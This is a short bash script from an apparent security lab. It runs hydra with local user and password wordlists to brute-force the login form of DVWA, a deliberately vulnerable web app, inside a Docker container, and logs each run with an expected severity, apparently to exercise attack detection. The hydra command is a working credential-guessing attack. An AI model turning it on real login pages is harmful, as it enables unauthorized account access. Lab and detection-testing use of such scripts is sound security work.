#!/usr/bin/env bash
# brute_force.sh — Skenario S5/S6: brute force login DVWA.
# attack_type: brute_force | expected_severity: medium (high bila berhasil)
# alat: hydra
# Jalankan di kontainer attacker:
#   docker compose -f lab/docker-compose.yml exec \
#     -e LAB_ACK=I_AM_IN_THE_LAB attacker /lab/scripts/brute_force.sh

set -euo pipefail
# shellcheck source=/dev/null
source "$(dirname "$0")/_common.sh"

USERLIST="${USERLIST:-/lab/wordlists/users.txt}"
PASSLIST="${PASSLIST:-/lab/wordlists/passwords.txt}"
[ -r "$USERLIST" ] || USERLIST="$SCRIPT_DIR/../wordlists/users.txt"
[ -r "$PASSLIST" ] || PASSLIST="$SCRIPT_DIR/../wordlists/passwords.txt"

echo "[S5] Brute force login DVWA di $TARGET"
timeout 180 hydra -I -t 4 -L "$USERLIST" -P "$PASSLIST" -s 80 -f "$TARGET" \
  http-get-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  >/dev/null 2>&1 || true

log_run "bf-$(date +%s)" "brute_force" "medium" "hydra" \
  "Brute force form login DVWA dengan wordlist lokal"
